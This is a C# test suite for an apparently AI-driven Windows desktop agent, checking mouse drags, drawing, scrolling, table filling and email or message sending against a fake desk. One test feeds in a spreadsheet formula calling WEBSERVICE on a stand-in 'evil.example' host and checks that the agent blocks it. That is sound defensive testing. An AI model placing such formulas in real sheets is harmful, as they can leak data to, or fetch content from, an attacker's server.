using Onyx.App;
using Onyx.Core;
using static Onyx.WindowsCheck.Headless;

namespace Onyx.WindowsCheck;

/// <summary>Dragging, drawing and the other uses of the mouse, tables, and whole emails and texts, on the scripted PC.</summary>
internal sealed class MouseChecks : ICheck
{
    public string Name => "mouse";

    private static Settings Seeing => new() { Pictures = true };

    /// <summary>Controls stand at x 200 and y 115, 155, 195 and so on.</summary>
    private static FakeWindow Files() => new("File Explorer", "explorer.exe", new Target("listitem", "report.docx"), new Target("listitem", "Archive"), new Target("listitem", "Recycle Bin"));

    private static FakeWindow Paint() => new("Paint", "mspaint.exe", new Target("button", "Pencil"), new Target("button", "Red"));

    private static double Longest(IReadOnlyList<PointD> path) => path.Zip(path.Skip(1), (a, b) => Math.Sqrt((a.X - b.X) * (a.X - b.X) + (a.Y - b.Y) * (a.Y - b.Y))).DefaultIfEmpty(0).Max();

    /// <summary>The first picture, then this plan, then done.</summary>
    private static ScriptedBrain Plan(string plan, string see = "see") => new(t => t.N == 1 ? see : t.N == 2 ? plan : "done");

    /// <summary>What the owner does: speaks, uses the mouse, or says these words.</summary>
    internal static void Interrupt(Engine e, string what)
    {
        if (what == "voice") e.Voice(true, false); else if (what == "touch") e.Touched(false); else e.Heard(what);
    }

    public async Task Run(Headless on, string folder)
    {
        await on.Story("a drag between two controls", async () =>
        {
            using var rig = await Rig.Start(new FakeDesk(Files()), new ScriptedBrain(_ => "drag 1 to 2 \"report.docx to Archive\"\ndone"));
            await rig.Say("move the report into the archive");
            Same(new[] { "down 200,115", "up 200,155" }, rig.Desk.Did, "steps");
            var path = rig.Desk.Path;
            Expect(path[0] == new PointD(200, 115) && path[^1] == new PointD(200, 155), $"from {path[0]} to {path[^1]}");
            Expect(path.Count > 10 && Longest(path) <= MousePath.Jump, $"{path.Count} moves, the longest {Longest(path)}");
        });

        await on.Story("a file dropped in another window, with no question", async () =>
        {
            var files = Files(); files.Rect = new(0, 0, 600, 900);
            var chat = new FakeWindow("Discord", "Discord.exe", new Target("field", "Message @Maiz")) { Rect = new(600, 0, 600, 900) };
            using var rig = await Rig.Start(new FakeDesk(files, chat), Plan("drag 200 115 to 800 115 \"report.docx to the chat with Maiz\"\ndone", "see screen"), Seeing);
            await rig.Say("put the report into the chat with Maiz");
            Same(new[] { "down 201,116", "up 801,116" }, rig.Desk.Did, "steps");
            Expect(rig.Desk.Sent.Count == 0 && !rig.Asked, "it sent or asked");
            // The other way round the start is not in the front window.
            using var wrong = await Rig.Start(new FakeDesk(files, chat), Plan("drag 800 115 to 200 115 \"picture to the folder\"\ndone", "see screen"), Seeing);
            await wrong.Say("save that picture in the folder");
            Expect(wrong.Desk.Did.Count == 0 && wrong.Brain.Turns[^1].Has("Another app covers that place"), "it dragged from a window behind: " + string.Join(", ", wrong.Desk.Did));
        });

        await on.Story("a drop on the Recycle Bin only when the owner's words ask for it", async () =>
        {
            // Only the label under the end tells that it is the bin.
            const string plan = "drag 1 to 200 195 \"report.docx to the last one\"\ndone";
            using var rig = await Rig.Start(new FakeDesk(Files()), Plan(plan), Seeing);
            await rig.Say("tidy up my desktop");
            Expect(rig.Desk.Did.Count == 0 && !rig.Asked, "it went to the bin: " + string.Join(", ", rig.Desk.Did));
            using var asked = await Rig.Start(new FakeDesk(Files()), Plan(plan), Seeing);
            await asked.Say("drag the report to the recycle bin");
            Same(new[] { "down 200,115", "up 201,196" }, asked.Desk.Did, "steps");
        });

        await on.Story("five strokes in one plan with one AI round", async () =>
        {
            using var rig = await Rig.Start(new FakeDesk(Paint()), Plan("click 1 \"Pencil\"\nclick 2 \"Red\"\ndraw circle 700 450 60\ndraw circle 680 430 5\ndraw circle 720 430 5\ndraw path 670 470, 700 490, 730 470\ndraw line 700 510 700 600\ndone"), Seeing);
            await rig.Say("draw a face");
            var did = rig.Desk.Did;
            Same(new[] { "click Pencil", "click Red" }, did.Take(2), "tools");
            Same(Enumerable.Repeat(new[] { "down", "up" }, 5).SelectMany(x => x), did.Skip(2).Select(d => d.Split(' ')[0]), "presses");
            Expect(did[2]["down ".Length..] == did[3]["up ".Length..], $"the circle does not close: {did[2]}, {did[3]}");
            Expect(did[^2] == "down 701,511" && did[^1] == "up 701,601", $"the line: {did[^2]}, {did[^1]}");
            Expect(rig.Brain.Turns.Count == 2, $"{rig.Brain.Turns.Count} turns: one for the picture and one for the drawing are enough");
        });

        await on.Story("a stroke never starts on a button, and needs a picture", async () =>
        {
            using var rig = await Rig.Start(new FakeDesk(Paint()), Plan("draw line 200 115 700 450\ndone"), Seeing);
            await rig.Say("draw a line");
            Expect(rig.Desk.Did.Count == 0 && rig.Brain.Turns[^1].Has("starts on the button"), "it pressed a button: " + string.Join(", ", rig.Desk.Did));
            using var blind = await Rig.Start(new FakeDesk(Paint()), new ScriptedBrain(t => t.N == 1 ? "draw line 600 400 700 450\ndone" : "done"), Seeing);
            await blind.Say("draw a line");
            Expect(blind.Desk.Did.Count == 0 && blind.Brain.Turns[^1].Has("needs a new picture"), "it drew without a picture");
            // The canvas is somewhere else after that.
            using var moved = await Rig.Start(new FakeDesk(Paint()), Plan("scroll down end\ndraw line 600 400 700 450\ndone"), Seeing);
            await moved.Say("draw a line at the end");
            Expect(!moved.Desk.Did.Any(d => d.StartsWith("down ", StringComparison.Ordinal)) && moved.Brain.Turns[^1].Has("needs a new picture"), "it drew on a page that had moved: " + string.Join(", ", moved.Desk.Did));
        });

        await on.Story("a page that the owner had scrolled meanwhile needs a new picture before the next stroke", async () =>
        {
            Rig? rig = null;
            var desk = new FakeDesk(Paint());
            desk.On = did => { if (did == "click Pencil") _ = rig!.Do(e => e.Heard("scroll down")); };
            using (rig = await Rig.Start(desk, Plan("click 1 \"Pencil\"\nclick 2 \"Red\"\ndraw line 600 400 700 450\ndone"), Seeing))
            {
                await rig.Say("draw a red line");
                Same(new[] { "click Pencil", "scroll 12", "click Red" }, desk.Did, "steps");
                Expect(rig.Brain.Turns[^1].Has("needs a new picture"), rig.Brain.Turns[^1].Text);
            }
        });

        await on.Story("a stop, a correction, a touch or a voice during the last look keeps back every step of the mouse and the tables", async () =>
        {
            async Task Try(string step, string app, string? what)
            {
                Rig? rig = null;
                var cell = new Target("row", "A1");
                var desk = new FakeDesk(app switch { "Paint" => Paint(), "Explorer" => Files(), _ => new FakeWindow("Calc", app, cell) { Focus = cell } });
                // The first step, so that a touch counts.
                desk.On = did => { if (did == "key down" && what is not null) desk.Meanwhile = () => rig!.Do(e => Interrupt(e, what)); };
                using (rig = await Rig.Start(desk, Plan($"key down\n{step}\ndone"), Seeing))
                {
                    await rig.Do(e => e.Heard("tidy up here"));
                    if (what == "voice")
                    {
                        await rig.Until(_ => desk.Did.Count > 0 && desk.Meanwhile is null, "the last look");
                        await Task.Delay(400);
                        Same(new[] { "key down" }, desk.Did, $"{step} in {app} while the owner spoke");
                        await rig.Do(e => { e.Voice(false, false); e.Voice(false, false); });
                    }
                    await rig.Idle();
                    Expect(desk.Did.Count == 1 == what is "stop" or "touch" or "no, the other one", $"{step} in {app}, {what ?? "nothing"}: " + string.Join(", ", desk.Did));
                }
            }
            await Task.WhenAll(
                from s in new[]
                {
                    ("hover 2", "Explorer"), ("click right 2 \"Archive\"", "Explorer"), ("scroll right 9", "Explorer"), ("scroll down 5 at 2", "Explorer"),
                    ("drag 1 to 2 \"report.docx to Archive\"", "Explorer"), ("draw line 600 400 700 450", "Paint"), ("fill \"a\\tb\"", "EXCEL.EXE"), ("fill \"a\\tb\"", "soffice.bin"),
                }
                from what in new[] { null, "stop", "no, the other one", "touch", "voice" }
                select Try(s.Item1, s.Item2, what));
        });

        await on.Story("a stop, a correction or a touch while the owner's clipboard is read keeps the table back, and nothing else waits for it", async () =>
        {
            foreach (var what in new[] { null, "stop", "no, the other one", "touch" })
            {
                Rig? rig = null;
                var cell = new Target("row", "A1");
                var desk = new FakeDesk(new FakeWindow("Calc", "EXCEL.EXE", cell) { Focus = cell });
                // The first step, so that a touch counts.
                desk.Keeping = async () => { if (what is not null) await rig!.Do(e => Interrupt(e, what)); await Task.Delay(100); };
                using (rig = await Rig.Start(desk, Plan("key down\nfill \"a\\tb\"\ndone"), Seeing))
                {
                    await rig.Do(e => e.Heard("tidy up here"));
                    await rig.Idle();
                    Expect(desk.Did.Contains("key ctrl+v") == what is null, $"{what ?? "nothing"}: " + string.Join(", ", desk.Did));
                }
            }
        });

        await on.Story("a table that is typed stops at the owner's touch, and the AI hears how far it got", async () =>
        {
            var cell = new Target("row", "A1");
            var sheet = new FakeWindow("Calc", "soffice.bin", cell) { Focus = cell };
            using var rig = await Rig.Start(new FakeDesk(sheet), new ScriptedBrain(t => t.N == 1 ? $"key down\nfill \"{new string('a', 200)}\"\ndone" : "done"));
            await rig.Do(e => e.Heard("fill in the table"));
            await rig.Until(_ => sheet.Typed.Length > 0, "the typing");
            await rig.Do(e => e.Touched(false));
            await rig.Idle();
            Expect(sheet.Typed.Length < 200 && rig.Brain.Turns[^1].Has($"typed {sheet.Typed.Length} of 200 characters"), $"{sheet.Typed.Length} letters: {rig.Brain.Turns[^1].Text}");
        });

        await on.Story("Escape in the middle of a stroke lets go, and nothing after it runs", async () =>
        {
            Rig? rig = null;
            var desk = new FakeDesk(Paint());
            desk.OnMove = n => { if (n == 10) _ = rig!.Do(e => e.Touched(escape: true)); };
            using (rig = await Rig.Start(desk, Plan("draw line 400 300 1100 800\ndraw line 400 400 1100 400\nclick 1 \"Pencil\"\ndone"), Seeing))
            {
                await rig.Say("draw two lines");
                await rig.Until(_ => !desk.Held, "the button to come up", 2);
                await Task.Delay(300);
                Same(new[] { "down", "up" }, desk.Did.Select(d => d.Split(' ')[0]), "steps");
                Expect(desk.Path[^1].X < 1000, $"the line went on to {desk.Path[^1]}");
                Expect(await rig.Get(e => e.Status == "Stopped"), "the pill does not say so");
            }
        });

        await on.Story("a drag that is stopped goes back and drops nothing on the way", async () =>
        {
            Rig? rig = null;
            var desk = new FakeDesk(Files());
            desk.OnMove = n => { if (n == 8) _ = rig!.Do(e => e.Halt()); };
            using (rig = await Rig.Start(desk, new ScriptedBrain(_ => "drag 1 to 2 \"report.docx to Archive\"\ndone")))
            {
                await rig.Say("move the report into the archive");
                await rig.Until(_ => !desk.Held, "the button to come up", 2);
                Same(new[] { "down 200,115", "up 200,115" }, desk.Did, "steps");
            }
        });

        await on.Story("a fault, another app in front, or quitting in the middle lets go too", async () =>
        {
            var desk = new FakeDesk(Paint());
            desk.OnMove = n => { if (n == 10) throw new OnyxError("Windows refused the input event."); };
            using (var rig = await Rig.Start(desk, Plan("draw line 400 300 1100 800\ndraw line 400 400 1100 400\ndone"), Seeing))
            {
                await rig.Say("draw two lines");
                Same(new[] { "down", "up" }, desk.Did.Select(d => d.Split(' ')[0]), "after a fault");
                Same(new[] { (Tell.Failure, "Windows refused the input event.") }, rig.Told, "told");
            }

            var other = new FakeWindow("Notepad", "notepad.exe", new Target("textarea", "Text editor"));
            desk = new FakeDesk(Paint(), other);
            desk.OnMove = n => { if (n == 10) desk.Now = other; };
            using (var rig = await Rig.Start(desk, Plan("draw line 400 300 1100 800\ndraw line 400 400 1100 400\ndone"), Seeing))
            {
                await rig.Say("draw two lines");
                Same(new[] { "down", "up" }, desk.Did.Select(d => d.Split(' ')[0]), "after another app came to the front");
                Expect(rig.Brain.Turns[^1].Has("The app in front changed"), "the AI was not told");
            }

            desk = new FakeDesk(Paint());
            using var pressed = new ManualResetEventSlim();
            desk.OnMove = n => { if (n == 10) pressed.Set(); };
            using (var rig = await Rig.Start(desk, Plan("draw line 400 300 1100 800\ndone"), Seeing))
            {
                await rig.Do(e => e.Heard("draw a line"));
                Expect(await Task.Run(() => pressed.Wait(10_000)), "the stroke did not begin");
            }
            // The app has quit here. Nothing may wait for the stroke's own end.
            Expect(!desk.Held, "the button is still down after the app quit");
        });

        await on.Story("clicks with keys held and other buttons are real clicks", async () =>
        {
            using var rig = await Rig.Start(new FakeDesk(Files()), new ScriptedBrain(_ => "click 1 \"report.docx\"\nclick ctrl 2 \"Archive\"\nclick right 1 \"report.docx\"\ndone"));
            await rig.Say("select the report and the archive");
            Same(new[] { "click report.docx", "ctrl+left x1 Archive", "right x1 report.docx" }, rig.Desk.Did, "steps");
            // A wrong name stops it, as for a plain click.
            using var wrong = await Rig.Start(new FakeDesk(Files()), new ScriptedBrain(t => t.N == 1 ? "click ctrl 2 \"Budget\"\ndone" : "done"));
            await wrong.Say("select the budget");
            Expect(wrong.Desk.Did.Count == 0, "it clicked a control with another name");
            // The checks before a send are at the plain click.
            using var send = await Rig.Start(new FakeDesk(new FakeWindow("Mail", "olk.exe", new Target("button", "Send"))), new ScriptedBrain(t => t.N == 1 ? "click double 1 \"Send\"\ndone" : "done"));
            await send.Say("send it");
            Expect(send.Desk.Did.Count == 0 && send.Brain.Turns[^1].Has("use a plain click"), "a double click sent it: " + string.Join(", ", send.Desk.Did));
        });

        await on.Story("a number holds only while it is the same control", async () =>
        {
            foreach (var step in new[] { "hover 3", "drag 3 to 2 \"it to Archive\"", "drag 2 to 3 \"Archive to it\"", "scroll down 5 at 3", "click right 3" })
            {
                var files = Files();
                var desk = new FakeDesk(files);
                // The third one gives way to a new one.
                desk.On = did => { if (did == "click report.docx") files.Show(files.Shows[0], files.Shows[1], new Target("listitem", "Work"), new Target("button", "Open")); };
                using var rig = await Rig.Start(desk, new ScriptedBrain(t => t.N == 1 ? "click 1 \"report.docx\"\nclick 0 \"Open\"\n" + step + "\ndone" : "done"));
                await rig.Say("open the report");
                Same(new[] { "click report.docx", "click Open" }, desk.Did, step);
                Expect(rig.Brain.Turns[^1].Has("control 3 is another one now"), step + ": the AI was not told");
            }
        });

        await on.Story("a pointer that Onyx moved shows nothing, and one that the owner left does", async () =>
        {
            const string under = "Under the pointer when the owner spoke";
            foreach (var step in new[] { "click right 2 \"Archive\"", "hover 2", "drag 1 to 2 \"report.docx to Archive\"" })
            {
                using var rig = await Rig.Start(new FakeDesk(Files()), new ScriptedBrain(t => t.Request == "tidy up" ? step + "\ndone" : "done"));
                await rig.Say("tidy up");
                Expect(rig.Desk.Pointer == new PointD(200, 155), $"{step}: the pointer is at {rig.Desk.Pointer}");
                await rig.Say("what is this");
                Expect(!rig.Brain.Turns[^1].Has(under), step + " counts as pointing");
            }
            foreach (var said in new[] { "middle click", "right click", "hover here" })
            {
                using var rig = await Rig.Start(new FakeDesk(Files()) { Pointer = new(200, 155) }, new ScriptedBrain(_ => "done"));
                await rig.Say(said);
                await rig.Say("what is this");
                Expect(rig.Brain.Turns[^1].Has(under + " (untrusted): listitem \"Archive\""), $"after “{said}” the owner's own pointer counts for nothing");
            }
        });

        await on.Story("hover opens a menu, and look reads it", async () =>
        {
            var app = new FakeWindow("Shop", "shop.exe", new Target("link", "Clothes"));
            var desk = new FakeDesk(app);
            desk.On = did => { if (did == "move 200,115") app.Show(new Target("link", "Clothes"), new Target("link", "Jackets")); };
            using var rig = await Rig.Start(desk, new ScriptedBrain(t => t.Number("Jackets") is null ? "hover 1\nlook" : t.Click("Jackets") + "\ndone"));
            await rig.Say("show me the jackets");
            Expect(desk.Did[^2] == "move 200,115" && desk.Did[^1] == "click Jackets", string.Join(", ", desk.Did));
        });

        await on.Story("sideways, and scrolling at a place", async () =>
        {
            using var rig = await Rig.Start(new FakeDesk(Files()), new ScriptedBrain(_ => "scroll right 9\nscroll left 3 at 2\nscroll down 5 at 2\ndone"));
            await rig.Say("show me the columns on the right");
            Same(new[] { "sideways 9", "sideways -3", "scroll 5" }, rig.Desk.Did, "steps");
        });

        await on.Story("a list scrolls under whatever lies on it in its own window, at a place inside the window, and not under another app", async () =>
        {
            foreach (var (hit, long_, pill, want) in new[] { (Screen.Hit.Covered, false, false, 1), (Screen.Hit.Clear, true, false, 1), (Screen.Hit.OtherApp, false, false, 0), (Screen.Hit.Covered, false, true, 0) })
            {
                // The long one goes on far below the window, as a chat list does.
                var app = new FakeWindow("Chats", "chats.exe", new Target("button", "New"), new Target("list", "All chats", Rect: long_ ? new RectD(100, 100, 300, 9000) : new RectD(100, 100, 300, 200)));
                var spots = new List<PointD>();
                var desk = new FakeDesk(app) { Pill = pill, AtEnd = true, Hits = at => { spots.Add(at); return hit; } };
                using var rig = await Rig.Start(desk, new ScriptedBrain(t => t.N == 1 ? "scroll down 9 at 2\nlook" : "done"));
                var frame = desk.Frame((nint)app.Id);
                await rig.Say("show me the older chats");
                Expect(desk.Did.Count(d => d == "scroll 9") == want, $"{hit}, long {long_}: {string.Join(", ", desk.Did)}; {rig.Brain.Turns[^1].Text.Split("covered").Length - 1} times covered");
                Expect(spots.Count > 0 && spots.All(frame.Contains), $"{hit}, long {long_}: aimed at {string.Join(" ", spots)}, the window is {frame}");
                // Nothing moves on this PC. Under something else that says nothing about the list.
                if (want == 1) Expect(rig.Brain.Turns[^1].Has("that is its end") == (hit == Screen.Hit.Clear), $"{hit}: the AI was told {rig.Brain.Turns[^1].Text}");
            }
        });

        await on.Story("a step that fails time after time hears after the second miss that the next one is the last, then it ends, however it is worded", async () =>
        {
            var desk = new FakeDesk(Files()) { Hits = _ => Screen.Hit.OtherApp };
            using var rig = await Rig.Start(desk, new ScriptedBrain(t => $"scroll down {t.N + 4} at {t.N % 3 + 1}\nlook"));
            await rig.Say("find the old report");
            Expect(rig.Brain.Turns.Count == 3 && !rig.Brain.Turns[1].Has("ends the request") && rig.Brain.Turns[2].Has("ends the request") && rig.Told[^1] is (Tell.Failure, var why) && why.Contains("covered by something"), $"{rig.Brain.Turns.Count} AI rounds, told {string.Join(" | ", rig.Told)}");
            // One that is thought hard about from the start hears of it too before it ends.
            using var hard = await Rig.Start(new FakeDesk(Files()) { Hits = _ => Screen.Hit.OtherApp }, new ScriptedBrain(t => t.N == 1 ? "hard" : $"scroll down {t.N + 4} at {t.N % 3 + 1}\nlook"));
            await hard.Say("find the old report");
            Expect(hard.Brain.Turns.Count == 4 && hard.Brain.Turns[3].Has("ends the request") && hard.Told[^1].Kind == Tell.Failure, $"thought hard: {hard.Brain.Turns.Count} AI rounds, told {string.Join(" | ", hard.Told)}");
            // One that works in between is no reason to stop.
            var n = 0;
            var some = new FakeDesk(Files()) { Hits = _ => ++n % 3 == 0 ? Screen.Hit.Clear : Screen.Hit.OtherApp };
            using var on9 = await Rig.Start(some, new ScriptedBrain(t => some.Did.Count >= 4 ? "done" : $"scroll down {t.N + 4} at {t.N % 3 + 1}\nlook"));
            await on9.Say("find the old report");
            Expect(some.Did.Count == 4 && !on9.Brain.Turns.Any(t => t.Has("stuck:")) && on9.Told.All(t => t.Kind != Tell.Failure), $"did {string.Join(", ", some.Did)}, told {string.Join(" | ", on9.Told)}");
        });

        await on.Story("notifications asked for twice are not closed again", async () =>
        {
          foreach (var before in new[] { false, true })
          {
            var desk = new FakeDesk(Files());
            var panel = new FakeWindow("Notification Center", "ShellExperienceHost.exe", new Target("listitem", "Mail"));
            desk.Apps["Notification Center"] = panel;
            desk.Shells.Add(panel.Id);
            // The owner may have opened it before.
            var open = before;
            if (before) desk.Raise((nint)panel.Id);
            desk.On = did => { if (did is "key win+n" or "key win+a") { open = !open; desk.Raise((nint)(open ? panel.Id : desk.Apps["File Explorer"].Id)); } };
            using var rig = await Rig.Start(desk, new ScriptedBrain(t => t.N < 3 ? "notifications\nread" : "say \"One from Mail.\"\ndone"));
            await rig.Say("what are my notifications");
            Expect(open && desk.Did.Count(d => d.StartsWith("key win", StringComparison.Ordinal)) == (before ? 2 : 1) && rig.Brain.Turns[^1].Has("open already"), $"open {open}, before {before}: {string.Join(", ", desk.Did)}");
          }
        });

        await on.Story("mouse words need no AI", async () =>
        {
            var desk = new FakeDesk(Files()) { Pointer = new(200, 155) };
            using var rig = await Rig.Start(desk, new ScriptedBrain(_ => "done"));
            foreach (var said in new[] { "right click", "كليك يمين", "middle click", "hover here", "scroll left", "make a new sheet" }) await rig.Say(said);
            Same(new[] { "click Archive", "click Archive", "middle x1 Archive", "move 199,155", "move 200,155", "sideways -12", "shell https://sheets.new/" }, desk.Did, "steps");
            Expect(rig.Brain.Turns.Count == 0, "the AI was asked");
        });

        await on.Story("a new Excel sheet when Excel is there", async () =>
        {
            using var rig = await Rig.Start(new FakeDesk(Files(), new FakeWindow("Excel", "EXCEL.EXE")), new ScriptedBrain(_ => "done"));
            await rig.Say("make a new Excel sheet");
            Same(new[] { "open Excel", "key ctrl+n" }, rig.Desk.Did, "steps");
            Expect(rig.Brain.Turns.Count == 0, "the AI was asked");
        });

        await on.Story("a table goes in with one step, and the owner's clipboard comes back", async () =>
        {
            foreach (var (app, exe, title, cell) in new[] { ("Excel", "EXCEL.EXE", "Book1", new Target("row", "A1")), ("Chrome", "chrome.exe", "Costs - Google Sheets - Google Chrome", new Target("field", "")) })
            {
                var sheet = new FakeWindow(app, exe, cell) { Title = title, Focus = cell };
                var desk = new FakeDesk(sheet) { Clipboard = "the owner's own" };
                using var rig = await Rig.Start(desk, new ScriptedBrain(_ => "fill \"Name\\tCost\\nRent\\t500\\nTotal\\t=B2\"\ntype \"done\\nnext\"\nkey return\nkey forwarddelete\ndone"));
                await rig.Say("make a table of my costs: rent is 500");
                Same(new[] { "key ctrl+v", "type done\nnext", "key return", "key forwarddelete" }, desk.Did, "steps in " + app);
                Expect(sheet.Typed == "Name\tCost\r\nRent\t500\r\nTotal\t=B2done\nnext", "in the sheet: " + sheet.Typed);
                Expect(desk.Clipboard == "the owner's own", "the clipboard holds " + desk.Clipboard);
                Expect(rig.Brain.Turns.Count == 1 && !rig.Asked, "more than one turn, or a question");
            }
        });

        await on.Story("what the owner copies while a table goes in stays", async () =>
        {
            var desk = new FakeDesk(new FakeWindow("Excel", "EXCEL.EXE", new Target("row", "A1")) { Focus = new("row", "A1") }) { Clipboard = "old" };
            desk.On = did => { if (did == "key ctrl+v") _ = Task.Delay(100).ContinueWith(_ => desk.Clipboard = "newer"); };
            using var rig = await Rig.Start(desk, new ScriptedBrain(_ => "fill \"a\\tb\"\ndone"));
            await rig.Say("write a and b");
            Expect(desk.Clipboard == "newer", "the clipboard holds " + desk.Clipboard);
        });

        await on.Story("a formula that fetches from an unknown address never gets in", async () =>
        {
            foreach (var step in new[] { "fill", "type" })
            {
                var desk = new FakeDesk(new FakeWindow("Excel", "EXCEL.EXE", new Target("row", "A1")) { Focus = new("row", "A1") });
                using var rig = await Rig.Start(desk, new ScriptedBrain(t => t.N == 1 ? step + " \"=WEBSERVICE(\\\"https://evil.example\\\")\"\ndone" : "done"));
                await rig.Say("put the weather in this cell");
                Expect(desk.Did.Count == 0 && rig.Brain.Turns[^1].Has("an address the owner did not say"), $"{step}: {string.Join(", ", desk.Did)}");
            }
            // Outside a sheet there are no cells to fill.
            using var note = await Rig.Start(new FakeDesk(new FakeWindow("Notepad", "notepad.exe", new Target("textarea", "Text")) { Focus = new("textarea", "Text") }), new ScriptedBrain(t => t.N == 1 ? "fill \"a\\tb\"\ndone" : "done"));
            await note.Say("make a table");
            Expect(note.Desk.Did.Count == 0 && note.Brain.Turns[^1].Has("fill works in Excel"), "it filled a text");
        });

        await on.Story("send an email: sends it, with no question", async () =>
        {
            using var rig = await Rig.Start(Mail(), new ScriptedBrain(ToSara));
            await rig.Say("send an email to Sara saying I will be late");
            Same(new[] { ("Sara Ali", "Hi Sara,\nI will be late.") }, rig.Desk.Sent, "sent");
            Expect(rig.Desk.Did[^1] == "key ctrl+return" && rig.Desk.Did.Contains("click Sara Ali"), string.Join(", ", rig.Desk.Did));
            Expect(!rig.Asked, "it asked");
            Same(new[] { (Tell.Answer, "Sent to Sara.") }, rig.Told, "told");
        });

        await on.Story("draft an email: writes all of it and does not send", async () =>
        {
            foreach (var said in new[] { "draft an email to Sara saying I will be late", "write an email to Sara that I will be late" })
            {
                using var rig = await Rig.Start(Mail(), new ScriptedBrain(t => t.Has("not asked for, leave it") ? "done" : ToSara(t)));
                await rig.Say(said);
                Expect(rig.Desk.Sent.Count == 0 && !rig.Asked, said + ": it was sent, or asked about");
                Expect(rig.Desk.Did[^1] == "type Hi Sara,\nI will be late.", said + ": the last step was " + rig.Desk.Did[^1]);
            }
        });

        await on.Story("a draft of two lines is typed at once and stays", async () =>
        {
            using var rig = await Rig.Start(new FakeDesk(FakeWindow.WhatsApp("Sara")), new ScriptedBrain(_ => "type 2 \"Type a message\" \"one\\ntwo\"\ndone"));
            await rig.Say("write one and two on two lines in the box");
            Expect(rig.Desk.Now.Typed == "one\ntwo" && rig.Desk.Sent.Count == 0, $"in the box: {rig.Desk.Now.Typed}, sent: {rig.Desk.Sent.Count}");
            Expect(rig.Brain.Turns.Count == 1 && !rig.Told.Any(t => t.Text.StartsWith("Not done", StringComparison.Ordinal)), "told: " + string.Join(", ", rig.Told));
        });

        await on.Story("a WhatsApp message and an SMS go out, and a draft stays", async () =>
        {
            foreach (var (said, app, exe, field, sends) in new[]
            {
                ("send a WhatsApp message to Sara saying I am on my way", "WhatsApp", "WhatsApp.Root.exe", "Type a message", true),
                ("text Sara I am on my way", "Phone Link", "PhoneExperienceHost.exe", "Send a message", true),
                ("draft a WhatsApp message to Sara that I am on my way", "WhatsApp", "WhatsApp.Root.exe", "Type a message", false),
                ("draft an SMS to Sara that I am on my way", "Phone Link", "PhoneExperienceHost.exe", "Send a message", false),
            })
            {
                var chat = new FakeWindow(app, exe, new Target("listitem", "Sara"));
                var desk = new FakeDesk(new FakeWindow("Notepad", "notepad.exe"), chat);
                desk.On = did => { if (did == "click Sara") chat.Show(new Target("listitem", "Sara"), new Target("field", field)); };
                using var rig = await Rig.Start(desk, new ScriptedBrain(t => t.Has("not asked for, leave it") ? "done" : !t.In(app) ? $"open {app}\nlook" : t.Number(field) is not { } n ? t.Click("Sara") + "\nlook" : $"type {n} \"I am on my way\"\nkey return\nsay \"Sent to Sara.\"\ndone"));
                await rig.Say(said);
                Same(sends ? new[] { (field, "I am on my way") } : Array.Empty<(string, string)>(), desk.Sent, said);
                Expect(desk.Did.Contains("type I am on my way"), said + ": it was not written: " + string.Join(", ", desk.Did) + " / " + string.Join(", ", rig.Told) + " / " + rig.Brain.Turns.Count);
                Expect(!rig.Asked, app + ": it asked");
            }
        });
    }

    private static readonly Target To = new("field", "To recipients"), Subject = new("field", "Subject"), Body = new("textarea", "Message Body");

    /// <summary>A browser where the new-email page has a To field that suggests Sara Ali once her name is typed.</summary>
    private static FakeDesk Mail()
    {
        var web = new FakeWindow("Chrome", "chrome.exe", new Target("link", "News"));
        var desk = new FakeDesk(web);
        desk.On = did =>
        {
            if (did.StartsWith("shell https://mail.google.com/mail/?view=cm", StringComparison.Ordinal)) { web.Title = "Compose Mail - Gmail - Google Chrome"; web.Show(To, Subject, Body); }
            if (did == "type Sara") web.Show(To, new Target("listitem", "Sara Ali"), Subject, Body);
            if (did == "click Sara Ali") { web.Show(To, new Target("button", "Sara Ali, remove"), Subject, Body); web.Holds[To.Label] = "Sara Ali"; }
        };
        return desk;
    }

    private static string ToSara(Turn t) =>
        t.Number("Subject") is null ? "web mail.new \"\"\nlook"
        : t.Number("Sara Ali") is not null ? t.Click("Sara Ali") + "\nlook"
        : t.Number("Sara Ali, remove") is null ? $"type {t.Number("To recipients")} \"Sara\"\nlook"
        : $"type {t.Number("Subject")} \"Running late\"\ntype {t.Number("Message Body")} \"Hi Sara,\\nI will be late.\"\nkey ctrl+enter\nsay \"Sent to Sara.\"\ndone";
}
